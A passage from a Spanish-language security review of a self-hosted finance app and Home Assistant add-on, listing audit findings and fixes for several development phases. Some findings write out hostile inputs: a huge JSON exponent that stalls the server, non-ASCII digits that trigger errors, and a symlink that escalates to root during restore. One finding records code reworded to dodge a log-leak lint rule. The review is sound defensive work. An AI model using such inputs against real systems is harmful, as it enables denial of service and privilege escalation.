- Niveles (INC-E1, WEB-I4): el primer estatuto de cada método público de `Categories` y
  `CashflowService` es `require_viewer` (lecturas) o `require_admin` (escrituras, `propose_rule`,
  lote); `Importer.preview_rows` exige `admin`. `guest` no obtiene nada (tampoco el árbol ni las
  reglas). Comprobado con un barrido del AST.
- LCE-I4 / INC-I1: los errores son códigos cerrados; `audit_log` solo lleva ids, nombres de columna
  y recuentos (`category.bulk_apply` con `scanned`, `changed`, `categories` y
  `only_uncategorized`); los logs, ids y recuentos. El IBAN se enmascara **antes** de truncar en el
  importador (`parse.py`) y en el alta y edición manual (`manual.py`, `mask=True` por defecto); no hay
  ninguna ruta nueva que guarde `description` o `counterparty` (el lote solo escribe columnas de
  categoría; las líneas de conciliación y de Portfolio Performance usan textos fijos).
- INC-D1: comparación literal (`==`, `startswith`, `in`), sin regex; valor ≤ 100 tras normalizar y
  entrada cruda ≤ 1 000; textos ≤ 200/120 desde el lector; ≤ 500 reglas comprobado dentro de
  `BEGIN IMMEDIATE`. `normalize_text` es idempotente en todos los puntos de código (barrido
  completo), así que una regla guardada siempre se vuelve a cargar. Peor caso medido: 500 reglas
  `contains` sin coincidencia × 10 000 filas con textos de 200/120 caracteres = 1,4 s.
- Lote: un `threading.Lock` de proceso (`E_BULK_BUSY`) y el recálculo con la huella dentro de la
  transacción de escritura (`BEGIN IMMEDIATE`): lo escrito es exactamente lo mostrado y dos
  confirmaciones simultáneas (también desde dos procesos) dan una aplicación y un `E_BULK_STALE` o
  `E_BULK_BUSY`. Plazo de 60 s con todo o nada.
- Proyección: texto decimal `-?[0-9]{1,3}(\.[0-9]{1,6})?` (sin exponente, `NaN` ni infinito), enteros
  `[0-9]{1,4}`, `bool` y `float` rechazados, rangos −20..20, 3/12 y 12..600.
- Migración 0005: CHECK de enumeraciones, longitudes y prioridad; la reconstrucción de `movement`
  conserva parejas y `AUTOINCREMENT` y recrea `ux_movement_opening`; `movement` solo se referencia a
  sí misma. Subida y bajada probadas.
- Demo: nombres y textos inventados (`QZ`, «Ficticio», «Demo»); IBAN de los tests construidos en
  ejecución. No se ha comparado con `private/`, por norma: el mantenedor debe pasar su lista local de
  términos (REP-I1) antes de fusionar.

| Id | Sev. | Hallazgo | Estado |
| --- | --- | --- | --- |
| F4b-M1 | Media | `set_override` reconstruye la lista de anulaciones en cada llamada: 20 000 anulaciones en un `resolve` cuestan ~18 s (medido) **dentro de `BEGIN IMMEDIATE`**, más que `busy_timeout` (5 s): los demás escritores (tarea de precios, otra importación) fallan con «database is locked». No hay límite del tamaño de `category_overrides` antes del bucle (`app/imports/categorize_rows.py:61-66`, `app/imports/service.py:500-507`) | **Corregido** (`91d2ba2`): tope antes de nada, fusión en un diccionario y una sola consulta `IN`; medido de nuevo: 20 000 anulaciones en un `resolve`, 0,05 s; 20 respuestas de 1 000, 1,0 s en total |
| F4b-B1 | Baja | Evasión de `caudal.no-sensitive-log`: la regla marcaba falsos positivos (el código literal `"category.add"` y nombres `*_id`), y el código se adaptó renombrando los eventos a `autocat.*`/`matcher_*` y con alias `target = category_id`. No filtra datos (solo ids y recuentos), pero ese patrón de alias es justo el que anula la regla con un dato real, y `_safe_field` deja pasar una palabra en minúsculas (p. ej. el nombre de un comercio) | Regla corregida en esta revisión (exime literales y `*_id(s)`; tests nuevos). **Corregido** (`91d2ba2`): eventos `category.*` y `category_rule.*` con `category_id`/`rule_id`, sin alias (`app/cashflow/categories.py:410-783`). La regla no seguía un alias local (`t = mv.counterparty`): nueva `caudal.no-sensitive-log-flow` (modo taint) en la segunda revisión. `_safe_field` sigue dejando pasar una palabra en minúsculas (riesgo residual, LCE-I1) |
| F4b-B2 | Baja | Los valores de regla admiten caracteres de control y de formato (bidi, `U+202E`, NUL), a diferencia de los nombres de categoría (`_clean_name`); se muestran a `viewer` (INC-T1, suplantación visual) (`app/core/categorize.py:80-90`) | **Corregido** (`91d2ba2`): `E_RULE_VALUE_CHARS` para `Cc` y `Cf` tras normalizar (`app/core/categorize.py:102`); quedan `Cs`, `Co` y `Cn` (F4b2-B2) |
| F4b-B3 | Baja | Un valor de regla puede contener un IBAN en claro, dato de un tercero que se guarda sin enmascarar (INC-I1) y que nunca coincide, porque los movimientos guardan el IBAN enmascarado (`app/cashflow/categories.py:516-531`) | **Corregido** (`91d2ba2`): `E_RULE_VALUE_PERSONAL` con `iban_spans` sobre el valor normalizado (con espacios y en minúsculas también; `app/cashflow/categories.py:528`); ver F4b2-M1 para el detector |
| F4b-B4 | Baja | El lote y las derivaciones de la vista previa (`resolve`, `commit`) recalculan todas las reglas dentro del bloqueo de escritura: con 500 reglas `contains` y 100 000 filas, ~14 s por derivación, más que `busy_timeout` | Abierto (sin cambios en `91d2ba2`): reintento con espera en la tarea de precios y en las rutas ante «database is locked», o calcular fuera del bloqueo y validar dentro con un contador de versión |
| F4b-B5 | Baja | La confirmación de una importación recalcula las categorías con las reglas del momento: si un `admin` cambia reglas entre la vista previa y la confirmación, se guarda algo distinto de lo mostrado (INC-T2), aunque el docstring dice «exactamente» | **Corregido** (`91d2ba2`): `BatchState.category_fp` (sha256 de fila, categoría, origen y regla; sin textos ni importes) guardada en cada derivación y comparada dentro de la transacción de `commit`: `E_PREVIEW_STALE`; una regla que no cambia nada no invalida |
| F4b-I1 | Info | `ManualMovements.update` no limpia la categoría de un movimiento que deja de ser categorizable (cambio de tipo o de instrumento); el cálculo la ignora (`is_categorizable`), sin efecto en cifras | **Corregido** (`91d2ba2`): se limpian categoría, origen y regla (`app/imports/manual.py:441-452`) |
| F4b-I2 | Info | Entradas sin tope antes de validar: `reorder_rules` (lista de ids), nombre de categoría (NFC antes de medir), `series(months=)` con un tipo no entero (`TypeError`). La fase 5 debe acotar el tamaño de la petición y convertir tipos antes de llamar | **Corregido** en el servicio (`91d2ba2`): `reorder_rules` acotada antes de ordenar, nombre medido antes de NFC, `months` con tipo comprobado. La fase 5 sigue debiendo acotar el tamaño de la petición |

Sin hallazgos críticos ni altos: la fase 4b no queda bloqueada por seguridad. F4b-M1 debe
corregirse antes de que la fase 5 exponga `resolve` con anulaciones por lotes.

#### Segunda revisión de la fase 4b (2026-12-20, commit `91d2ba2`)

Alcance: `d19313a..91d2ba2` (servicios movidos a `app/cashflow/`, `app/core/roles.py`,
`app/db/clock.py`, fusión de anulaciones, huella de la vista previa, caché de `preview_rows`,
validación de valores de regla, limpieza de categoría en `ManualMovements.update`). Herramientas:
bandit (`-c pyproject.toml -r app scripts`) y ruff sin hallazgos; semgrep 1.190.0 como en CI (tests
de reglas y escaneo de `app` y `.github` con `.semgrep` y los conjuntos del registro): 0 hallazgos con
285 reglas; gitleaks sobre el commit sin fugas; pip-audit y Trivy no aplican. 212 tests de la fase en
verde. Barrido del AST: todo método público de `Categories` y `CashflowService` empieza con
`require_viewer` o `require_admin`; `Importer.preview_rows` exige `admin` antes de leer el lote y de
consultar la caché. Textos nuevos de tests y demo inventados (`Qz Shop`, «Ficticio»); sin comparar con
`private/`, por norma.

Verificado: F4b-M1, F4b-B1 (código), F4b-B2, F4b-B3, F4b-B5, F4b-I1 y F4b-I2 (servicio) corregidos;
F4b-B4 sigue abierto. Caché de `preview_rows`: clave `(batch_id, state)` con el estado completo, así
que cada respuesta o derivación cambia la clave; los identificadores de `import_batch` no se reutilizan
(no se borran lotes); el estado `preview` se comprueba antes de la caché, así que un lote confirmado,
descartado o caducado no sirve filas; solo se guarda si la huella coincide con la de la vista previa; un
`threading.Lock` protege el `OrderedDict`. Herramientas de seguridad: `caudal.no-sensitive-log-flow`
(modo taint) añadida a `.semgrep/caudal.yml` con sus casos en `tests/semgrep/caudal.py`; 0 falsos
positivos en `app`, `scripts` y `demo`.

| Id | Sev. | Hallazgo | Estado |
| --- | --- | --- | --- |
| F4b2-M1 | Media | `_iban_spans` pone en mayúsculas carácter a carácter y guarda **una** posición por carácter, pero `ch.upper()` da 2 o 3 caracteres en 102 puntos de código (`ß`, `ŉ`, `ǰ`, `ΐ`...): los índices se desalinean. Con k de esos caracteres antes de un IBAN en la misma celda, `mask_ibans` enmascara k posiciones más a la derecha y deja **en claro los k primeros caracteres del IBAN** (18 `ß` → `<los 18 primeros caracteres del IBAN>…` guardado); con más, `IndexError` y la importación falla. Afecta a descripción y contraparte de importaciones y altas manuales (INC-I1, PER-I1) y, en la fase 4b, al alta de reglas (`ǰ` sobrevive a `casefold`: `IndexError` sin código cerrado). Anterior a la fase 4b (fase 3), encontrado ahora (`app/imports/personal.py:125`, `app/imports/values.py:332-347`) | Corregido: `_iban_spans` solo pone en mayúsculas los caracteres ASCII (el resto ocupa una posición neutra), así que las posiciones son 1:1; tests con `ß`, `ǰ`, `ﬁ`, `ŉ`, `ΐ` y propiedad de `hypothesis` «ningún IBAN válido sobrevive a `mask_ibans`» (`tests/imports/test_personal.py`) |
| F4b2-B1 | Baja | La caché de `preview_rows` retiene hasta 3 listas completas de filas categorizables con descripción y contraparte: medido, 81 MB por lote de 100 000 filas con texto Latin-1 (más con caracteres fuera de Latin-1); hasta ~250-600 MB residentes en un add-on de Home Assistant, y textos de terceros en memoria tras confirmar o descartar hasta que se desalojan (`app/imports/service.py:125`, `:459-488`) | Corregido: la caché se acota a 100 000 filas entre todos los lotes y se vacía al confirmar, descartar, caducar y deshacer; test en `tests/integration/test_cashflow_demo.py` |
| F4b2-B2 | Baja | `_check_value` solo rechaza `Cc` y `Cf`; un sustituto suelto (`Cs`, p. ej. `"\ud800"` desde un JSON con escape) pasa la validación y falla al escribir en SQLite (`UnicodeEncodeError`, error 500 en la fase 5); `Co`/`Cn` se aceptan (`app/core/categorize.py:102`) | Corregido: `_check_value` rechaza toda la categoría `C*` (incluye `Cs`, `Co`, `Cn`); test en `tests/core/test_categorize.py` |
| F4b2-I1 | Info | El mensaje del commit dice que la regla de logs «captura valores pasados por alias»: `caudal.no-sensitive-log` solo ve la expresión escrita en la llamada (`target=mv.counterparty`), no un alias local ni `str(mv.description)`. Cubierto ahora por `caudal.no-sensitive-log-flow` | Corregido en esta revisión (configuración de herramientas) |
| F4b2-I2 | Info | Una respuesta puede guardar anulaciones de filas que no existen en el lote (acotadas a 20 000; no se aplican). Una fila servida desde la caché no refleja cambios posteriores de cuenta (`track_cashflow`) o de archivado de categoría hasta la siguiente derivación; la confirmación los recalcula | Aceptado |

Sin hallazgos críticos ni altos: la fase 4b no queda bloqueada por seguridad. F4b2-M1, F4b2-B1 y F4b2-B2 quedan corregidos.

### 8.6 Revisión de la fase 5: interfaz, autenticación, add-on, Docker y MQTT (2026-12-21)

Alcance: `e3d32ef..b86b0e8` (división del CI, `app/api`, `app/auth`, `app/mqtt`, `app/i18n`,
`app/web`, `addon/`, `docker/`, trabajo `container` del CI). No incluye los cambios sin confirmar
de otro agente en `app/web`, `app/i18n/locale`, `tests/e2e`, `pyproject.toml` y `uv.lock`, que
necesitan su propia revisión. Herramientas: bandit (`app`, `scripts`, `docker`) y ruff (reglas S)
sin hallazgos; semgrep 1.190.0 con `.semgrep` y los conjuntos del CI sobre `app` y `.github`: **1
hallazgo** (`python.lang.security.audit.regex-dos.regex_dos` en `app/i18n/catalog.py:30`, falso
positivo que hará fallar el trabajo `semgrep` del CI; F5-B1); con `p/dockerfile` sobre `docker/`, 2
falsos positivos esperados (la etapa `addon` es root por D-04); pip-audit sin vulnerabilidades
conocidas; gitleaks sobre el rango sin fugas; Trivy, hadolint, zizmor y actionlint no disponibles
en local (los ejecuta el CI). 1 144 tests de `tests/api` (seguridad, Ingress, independiente, TLS,
matriz), `tests/auth`, `tests/mqtt` y `tests/packaging` en verde. Datos: sin nombres de entidades,
IBAN ni ISIN reales en el diff fuera de `vendor/` (búsqueda por nombres de entidades y patrones);
usuarios de prueba inventados (`alice`, `bob`, `carol`); no se ha comparado con `private/`, por
norma.

Correcto:

- Puerta de Ingress (ING-S1, ING-S2): par TCP exacto `172.30.32.2` antes de leer ninguna cabecera,
  403 sin cuerpo; `X-Remote-User-Id` `^[0-9a-f]{32}$`; `X-Ingress-Path` con la regla fija;
  uvicorn sin `proxy_headers` y `forwarded_allow_ips` vacío; `X-Forwarded-For` nunca en Ingress.
  Nueva regla `caudal.identity-headers-only-at-edge` (las cabeceras de identidad solo se leen en
  `app/api/edge.py`).
- Orden de comprobación (WEB-E2, WEB-I4): identidad desde la BD → nivel → contraseña pendiente →
  CSRF → confirmación escrita → reautenticación, todo en la dependencia y antes de cargar objetos;
  el 403 por nivel es el mismo cuerpo fijo; ids con el convertidor `int`. El registro de rutas
  coincide con SPEC 9 (más `GET /instruments` y el estado del lote, A); la matriz recorre todas las
  rutas × 4 identidades × 2 modos. `caudal.require-level` ampliada a `mount`, `@route` de
  Starlette, websockets y `head`/`options`/`trace`.
- Portada `guest`: contexto de primitivos con lista cerrada; test de centinelas de la demo.
- CSRF HMAC ligado a `public_id` / `X-Remote-User-Id` / `anonymous`, 12 h, comparación en tiempo
  constante, `Sec-Fetch-Site` distinto de `same-origin` rechazado.
- Sesiones: 256 bits, solo SHA-256 en BD, `__Host-` con `Secure; HttpOnly; SameSite=Strict`, 30 min
  / 12 h, rotación al iniciar sesión y al reautenticar, cierre de las demás al cambiar o restablecer
  la contraseña. argon2id `t=3, m=64 MiB, p=4` sobre HMAC con `pepper.key` (`0600`); hash ficticio
  para usuarios inexistentes.
- `/setup`: 404 con usuarios, token de 128 bits, solo su huella, 24 h, consumo en la misma
  transacción que crea el administrador.
- TLS: `cert` exige `0600`, par coherente y no caducado; `self-signed` P-256, 397 días, `O_EXCL` +
  `O_NOFOLLOW`; `allowed_hosts` sin comodines; `proxy` sin proxy de confianza o sin HTTPS se trata
  como `off`. `log_for_operator` con alfabeto `[A-Za-z0-9:_.-]`.
- Cabeceras y CSP idénticas a §6 por modo (nonce de 128 bits por respuesta, sin `unsafe-*`),
  `no-store` en lo dinámico, sin `Server`. **Desviación aceptada**: con `proxy` Caudal no emite
  HSTS (SPEC 9.2 y criterio 2c; lo pone el proxy), al revés que la tabla de §6.2.
- Estáticos: segmentos `.`/`..`/ocultos y `\` rechazados, `resolve()` + `is_relative_to`, lista de
  extensiones. JS de terceros con SRI sha384 que coincide con los ficheros y con `VENDOR.md`.
- Exportación: `POST`, A+R, 1 por minuto, nombre fijo, prefijo `'` en texto, sin usuarios,
  sesiones, claves ni token de primer arranque; `export.data` con solo el tamaño.
- MQTT: credenciales solo de Supervisor (URL literal, sin redirecciones, 64 KiB, pydantic
  estricto), `retain` solo en configuración, única suscripción `homeassistant/status`, `slug` con
  CHECK `[a-z0-9_]` (sin inyección de temas), solo agregados de la lista cerrada.
- Add-on: `ingress` sin puertos, `homeassistant_api`, `hassio_api`, `auth_api`, `docker_api`,
  `full_access` y `host_network` a `false`, `map` vacío, `panel_admin: false`. Imagen: bases por
  digest, `uv sync --locked`, `.dockerignore` por lista blanca (no entra `private/`), `USER 10001`
  en la independiente; compose con `read_only`, `cap_drop: ALL`, `no-new-privileges` y
  `127.0.0.1:`. CI `container`: binarios por SHA-256, `contents: read`, sin expresiones en `run`.

| Id | Sev. | Hallazgo | Estado |
| --- | --- | --- | --- |
| F5-M1 | Media | El retardo de inicio de sesión no es atómico: `check` → verificación argon2 → `record_failure` (`app/auth/users.py:138-172`, `app/auth/throttle.py:88-118`). Medido: 30 intentos simultáneos con contraseña errónea sobre la misma cuenta y la misma IP se verifican **los 30** (multiplica por el tamaño del pool de hilos, 40 por defecto, los intentos por ventana de AUT-S1). Además cada verificación reserva 64 MiB: 40 peticiones anónimas simultáneas ≈ 2,5 GiB, más que `mem_limit: 1536m` del compose (OOM sin autenticar). `/setup` calcula el hash **antes** de comprobar el token (`users.py:108`), sin retardo | **Corregido** (2026-12-21): semáforo de 2 operaciones de argon2 con espera de 2 s y `503 E_LOGIN_BUSY`; intento reservado bajo cerrojo antes de verificar y devuelto si acierta; `/setup` comprueba el token antes del hash. Tests: `tests/api/test_review5_auth.py` (30 intentos paralelos → 1 verificación) |
| F5-M2 | Media | D-04 incompleta: en el add-on, código como root procesa ficheros de `/data` que escribe el UID 10001. `entrypoint.sh:12` ejecuta `dbtool.py restore` como root antes de bajar privilegios, y `restore` copia con `shutil.copyfile` a `caudal.db.restoring`, que sigue un enlace simbólico plantado (escritura arbitraria como root, `docker/dbtool.py:85-88`); `backup_pre`/`backup_post` se ejecutan dentro del contenedor con el usuario de la imagen (`USER root`) y abren con SQLite una base controlada por la aplicación, con comprobaciones de enlace TOCTOU (`dbtool.py:42-56`). Un compromiso de la aplicación pasa a root en el siguiente arranque o copia | **Corregido** (2026-12-21): `docker/drop.sh`; root solo hace `chown -hR`; restauración y ganchos `backup_pre`/`backup_post` como 10001; `dbtool.py` con `O_EXCL\|O_NOFOLLOW` y `lstat`. Tests: `tests/packaging` |
| F5-B1 | Baja | El CI fallará en el trabajo `semgrep`: `regex_dos` en `app/i18n/catalog.py:30`. Falso positivo (cabecera ≤ 256, ≤ 20 elementos, cada repetición empieza por `-`, sin ambigüedad) | **Corregido** (2026-12-21): `nosemgrep` con el motivo en `app/i18n/catalog.py`; semgrep con los conjuntos del CI sin hallazgos |
| F5-B2 | Baja | Errores 500 genéricos (sin datos) con entradas hostiles: `str.isdigit()` acepta dígitos no ASCII (`²`) y `int()` falla en `app/auth/csrf.py:32`, `app/api/edge.py:137` (`Content-Length`) y `app/api/routes/common.py:67` (`/cashflow/²²²²-01` → 500, medido); JSON anidado → `RecursionError` (`app/api/body.py:56`, medido); `%00` en `/static/` → `ValueError` (`system.py:72`, medido); YAML no UTF-8 en `/profiles/import` (`profiles_routes.py:165`); `HaRoleError` (`E_HA_USERS_LIMIT`) sin manejador | **Corregido** (2026-12-21): `isascii()`, `RecursionError`, NUL en `/static`, `UnicodeDecodeError` → 400 `E_PROFILE_ENCODING`, `HaRoleError` registrado (503). Tests: `tests/api/test_review5_edge.py` |
| F5-B3 | Baja | Con cabeceras de identidad repetidas gana la primera (`edge.py:68-72`; medido con dos `X-Remote-User-Id`). El Supervisor construye las cabeceras en un diccionario y descarta las del cliente, así que hoy no es explotable, pero la defensa depende de él | **Corregido** (2026-12-21): 403 con cabeceras de identidad repetidas; prueba **[V]** añadida a `docs/addon-checklist.es.md` (pendiente de ejecutar en HA OS) |
| F5-B4 | Baja | ING-E4 (1): promover a `admin` no deja el aviso persistente a los demás administradores; solo `audit_log` (`app/auth/ha.py:248-276`, `UserService.set_role`) | **Corregido** (2026-12-21): `app/auth/notices.py`, `POST /notices/{id}/dismiss` y clave `notices` en la portada (WEB_FOUNDATION). Falta que la interfaz lo muestre |
| F5-B5 | Baja | Lista local de contraseñas comunes de ~60 entradas (`app/auth/passwords.py:22-86`); ASVS 2.1.7 pide del orden de las 1 000-10 000 más comunes que cumplen la política | **Corregido de otra forma** (2026-12-21): sin lista de 10 000 (casi no hay entradas de ≥ 12 caracteres en las listas públicas); comprobación local más fuerte (DECISIONS) |
| F5-B6 | Baja | ASVS 2.2.3 / AUT-S7: `previous_failed_logins` solo va en el JSON de `/login`; la interfaz no lo muestra | **Corregido** (2026-12-21): `notices.previous_failed_logins` en la primera página tras iniciar sesión. Falta que la interfaz lo muestre |
| F5-B7 | Baja | El retardo por cuenta permite a cualquiera mantener una cuenta existente con 15 min de espera indefinidamente (riesgo conocido de ASVS 2.2.1) y distingue cuentas existentes de inexistentes por `Retry-After` tras 30 min (las inexistentes se olvidan; `throttle.py:17-18, 99-106`) | **Corregido** (2026-12-21): retardos por (cuenta, IP) y por IP, misma tabla para cuentas existentes e inexistentes, olvido a los 30 min. Revisor I6: se reintroduce una capa por cuenta, persistente, desde el fallo 21 desde el último acceso correcto (`2^(n-21)` s, tope 15 min), con la misma regla en memoria para cuentas inexistentes; riesgo residual de ASVS 2.2.1 aceptado (`tests/api/test_login_account_delay.py`) |
| F5-B8 | Baja | Cobertura del CI más estrecha que §5: semgrep solo `app .github` (no `docker/`, `scripts/` ni `p/dockerfile`); `trivy config` solo HIGH/CRITICAL y solo `docker/` (§5.7: MEDIUM+ y `addon/`); sin verificación de los JS contra el tarball de npm (SUM-T2; `VENDOR.md` cita `tests/web/test_static.py`, que no existe) | **Corregido** (2026-12-21): semgrep sobre `app scripts docker addon .github` con `p/dockerfile`, `trivy config` MEDIUM+ sobre `docker addon`, bandit sobre `docker`, `tests/packaging/test_vendor.py`; `trivy` no disponible en local (lo ejecuta el CI) |
| F5-B9 | Baja | `apparmor: true` sin perfil propio (`addon/apparmor.txt`), frente a CON-E3 | **Corregido** (2026-12-21): `addon/apparmor.txt`; verificación **[V]** en HA OS en la lista de comprobación |
| F5-B10 | Baja | DECISIONS dice «sin `pip` ni `apt` en la imagen», pero `python:3.12-slim` trae `pip`, `apt` y `dpkg`; el test solo mira el Dockerfile | **Corregido** (2026-12-21): `pip`, `setuptools`, `wheel`, `apt` y `dpkg` desinstalados de la etapa final; DECISIONS corregida |
| F5-B11 | Baja | `navigate()` (`app/web/static/js/app.js:41-44`) rechaza `//` pero no `/\`, que los navegadores tratan como `//` (redirección externa). Hoy ninguna entrada del atacante llega (el servidor rechaza `\` en `next`) | Abierto: pertenece a `app/web/static/js/app.js` (agente de interfaz) |
| F5-B12 | Baja | Exportación CSV sin BOM ni comillas en todo texto (LCE-T2) y prefijo solo si el primer carácter es de fórmula (no tras espacios iniciales) (`system.py:200-230`) | **Corregido** (2026-12-21): BOM, texto entrecomillado y guarda tras quitar espacios iniciales |
| F5-B13 | Baja | `CAUDAL_SETUP_TOKEN`: cada arranque sin usuarios renueva la caducidad de 24 h del mismo token (`setup.py:77-79`) y la variable queda en la configuración del contenedor | **Corregido** (2026-12-21): el token de `CAUDAL_SETUP_TOKEN` no renueva su caducidad al reiniciar |
| F5-I1 | Info | Con la opción `admins` no vacía pero sin ningún administrador efectivo, un `viewer` asignado sigue viendo datos (`ha.py:215-222`); SPEC 9.1 dice que todos ven la portada. Y quitar un nombre de `admins` deja al usuario con su `assigned_role` (normalmente `guest`), no como «admin ordinario» (ING-E3) | **Corregido** (2026-12-21): el código sigue SPEC 9.1 (sin administrador efectivo, todos ven solo la portada); ING-E3 corregido |
| F5-I2 | Info | `PermissionError` se traduce en el 403 genérico: un error de permisos del sistema de ficheros se ve como «sin permiso»; los avisos de MQTT con espacios salen como `LOG_UNSTRUCTURED`; un usuario con contraseña pendiente que tarda > 5 min no puede pasar `/reauth` (G) para cambiarla (GR) | **Corregido** (2026-12-21): `PermissionError` del sistema → 500; códigos de MQTT sin espacios; `/reauth` con contraseña pendiente |

Sin hallazgos críticos ni altos: la fase 5 no queda bloqueada por seguridad. F5-M1 y F5-M2 deben
corregirse antes de publicar la imagen (fase 6); F5-B1 antes de fusionar, porque rompe el CI.

#### 8.6.1 Revisión delta tras las correcciones del revisor (2026-12-21)

Alcance: cambios sin confirmar sobre `fe100d9` (retardo persistente por cuenta, registro de
denegaciones, página de error HTML, JSON con `Decimal`, mínimo TLS 1.2, barrido de `/data/tmp` al
arrancar, 303 del gasto previsto, retirada de sensores de titulares archivados, caché
`daily_account_value`/`daily_flow` y sus ganchos de invalidación, coma decimal y textos de error de
la interfaz). Herramientas sobre los ficheros cambiados: ruff (S) y bandit sin hallazgos; semgrep
con `.semgrep` y `p/python`, `p/fastapi`, `p/secrets` (Python) y `p/javascript`, `p/xss` (JS y
`error.html`) sin hallazgos; gitleaks sobre el diff y los ficheros nuevos sin fugas. Datos: solo
usuarios e ISIN inventados (`QZ…`); no se ha comparado con `private/`, por norma.

Correcto: `ACCESS_DENIED` solo con un motivo de una lista cerrada (`gate`, `csrf`, `level`), sin
identidad, ruta ni IP, y con 10 líneas por motivo y minuto más un resumen (sin inyección ni
inundación del log); `error.html` solo muestra el código cerrado, con autoescape, igual para un id
existente y uno inexistente; el 303 de `/planned-expenses/{id}` usa `ingress_path` validado con
`fullmatch` de `/api/hassio_ingress/[A-Za-z0-9_-]{1,128}` y un id entero (sin redirección
abierta); `TmpFiles.purge` no sigue enlaces; la caché rellena dentro de `BEGIN IMMEDIATE` y, si
falla, calcula desde el libro; `tojson` en atributos con comilla simple escapa `'`; la expresión de
`plain()` en `movements.js` es lineal.

| Id | Sev. | Hallazgo | Estado |
| --- | --- | --- | --- |
| F5d-M1 | Media | `json.loads(..., parse_float=Decimal)` (`app/api/body.py:62`) convierte `1e10000000` en un `Decimal` que pydantic pasa a `int` creando un entero de diez millones de dígitos. Medido: `POST /planned-expenses` con `"category_id": 1e10000000` (70 bytes) tarda **10,2 s** en dar 400; el coste crece de forma superlineal con el exponente (`1e100000000` → minutos y decenas de MiB). `parse()` corre en el bucle de eventos, así que bloquea a todos los usuarios. Antes, el número se convertía en `inf` y se rechazaba al momento. Exige sesión de `admin` y CSRF | **Corregido** (2026-12-21): `_parse_float`/`_parse_int` en `app/api/body.py` rechazan literales de más de 40 caracteres o con `abs(adjusted()) > 30` (`E_BODY_INVALID`). Tests: `tests/api/test_review6_fixes.py::test_huge_json_numbers_are_a_fast_400`, `::test_the_number_parser_is_fast_and_keeps_small_decimals` |
| F5d-B1 | Baja | Oráculo de existencia de cuenta en el retardo persistente: `app_user.failed_logins` no caduca, pero la copia en memoria de las cuentas inexistentes se olvida a las 24 h, al reiniciar o al desalojarse (10 000 entradas) (`app/auth/throttle.py:33-36, 187-200, 227-228`). Medido: tras 30 fallos y 25 h, dos intentos desde IP nuevas dan `E_LOGIN` y `E_LOGIN_THROTTLED` (`Retry-After: 901`) para una cuenta existente, y `E_LOGIN` dos veces para una inexistente. Contradice AUT-S1/AUT-I1 | **Corregido** (2026-12-21): migración 0006 (`app_user.slow_failures`, `last_failed_at`); un fallo 24 h después del anterior reinicia la cuenta de la capa lenta (igual que la copia en memoria de las inexistentes); `failed_logins` (ASVS 2.2.3) no cambia. Tests: `tests/api/test_review6_fixes.py::test_after_25_hours_known_and_unknown_accounts_answer_alike`, `::test_the_aviso_counter_is_unchanged_by_the_window`, `::test_a_restart_forgets_the_same_as_the_clock`. Residual: dentro de las 24 h un reinicio olvida las cuentas inexistentes pero no las reales (persistirlas exigiría guardar nombres arbitrarios); es el compromiso de AUT-S1 |
| F5d-B2 | Baja | Claves repetidas en un objeto JSON: `json.loads` se queda con la última sin avisar (`app/api/body.py:62`), mientras que en consulta y formulario se rechazan (ASVS 5.1.1) | **Corregido** (2026-12-21): `object_pairs_hook` en `app/api/body.py`. Test: `tests/api/test_review6_fixes.py::test_duplicate_json_keys_are_refused` |
| F5d-B3 | Baja | El relleno de la caché recorre cada cuenta desde su primera actividad hasta hoy dentro del bloqueo de escritura (`app/db/value_cache.py`, `_apply`); se dispara en una lectura tras cualquier invalidación. Medido: una cuenta con un movimiento de 1900 son 48 507 filas en 0,64 s; con decenas de cuentas de valores antiguas el bloqueo supera el `busy_timeout` de 5 s y las escrituras concurrentes fallan. Exige un usuario que escriba (fechas desde 1900) | **Corregido** (2026-12-21): `DailyValueCache._fill` calcula sin bloqueo de escritura y escribe en lotes de 2000 filas comprobando huella del libro (nº e id máximo de movimientos) y generación de invalidación (`bump_cache_generation`); si cambia, descarta y responde sin caché; 100 000 filas como máximo por petición (el trabajo diario completa el resto). Tests: `tests/db/test_value_cache_batches.py` (`test_a_writer_is_not_blocked_during_a_large_refill`, `test_rows_computed_from_an_older_ledger_are_discarded`, `test_an_invalidation_during_the_computation_discards_the_rows`, `test_the_work_per_request_is_bounded_and_the_daily_job_finishes`) |
| F5d-I1 | Info | Los 403 que llegan del dominio (`PermissionError` → `Denied` en `domain_error`) no pasan por `DENIALS.note`; hoy la dependencia de nivel los precede, así que la cobertura de 7.2.2 depende de ese orden | **Corregido** (2026-12-21): `domain_error` anota `DENIALS.note("level")`. Test: `tests/api/test_review6_fixes.py::test_domain_permission_errors_are_logged_as_level_denials` |
| F5d-I2 | Info | Con la capa persistente, un tercero sin cuenta puede dejar a un administrador del modo independiente sin poder entrar (ni con la contraseña correcta ni con `/reauth`) con un intento cada 15 min tras unos 32 fallos, también tras reiniciar. Es el riesgo de ASVS 2.2.1 ya aceptado en AUT-S1, ahora persistente | Aceptado (AUT-S1); recomendable eximir a un navegador con un acceso correcto previo (cookie de dispositivo) |

`tests/web/test_error_texts.py::test_every_api_error_code_has_a_translated_message` fallaba: el
evento de log `CACHE_REFRESH_FAILED` (`app/api/jobs.py`) se toma por código de API (corregido: ahora es
`CACHE_REFRESH_FAILED`). Sin hallazgos críticos ni altos: el delta no queda bloqueado; F5d-M1 debe corregirse
antes de fusionar porque es una regresión de este cambio.

### 8.7 Revisión de la fase 6: endurecimiento, recorridos, publicación y documentación (2026-12-21)

Alcance: `b002776..290ed0d` (`app/cli.py`, avisos de credenciales, `Content-Disposition` de JSON,
casilla de mostrar contraseña, arranque con base de datos dañada o migración fallida,
`release.yml`, `nightly.yml`, `ci.yml`, `dependabot.yml`, `.github/tools/`,
`scripts/make_local_addon.sh`, `tests/deploy`, `tests/e2e` (proxy de los recorridos),
`docs/user/**`, `docs/RELEASE.md`, `docs/BACKUP.md`, `docs/OPERATIONS.md` y §7). `docker/drop.sh`
y `docker/entrypoint.sh` no cambian en el rango; se revisan por su relación con la CLI.
Herramientas, siempre limitadas a `app scripts docker addon tests .github docs`: bandit
(`app scripts docker`) y ruff `S` sin hallazgos; gitleaks sobre el rango sin fugas; actionlint
1.7.12 y zizmor 1.33.1 (`--offline --min-severity low`) sin hallazgos; tests de las reglas semgrep
propias en verde (11/11 y 1/1); semgrep 1.190.0 con la misma orden que el CI (`.semgrep`,
`p/python`, `p/secrets`, `p/owasp-top-ten`, `r/python.sqlalchemy`, `r/python.lang.security`,
`p/github-actions`, `p/dockerfile` sobre `app scripts docker addon .github`): **4 hallazgos
bloqueantes** en `.github/dependabot.yml` (F6-M2), es decir, el trabajo `semgrep` del CI falla;
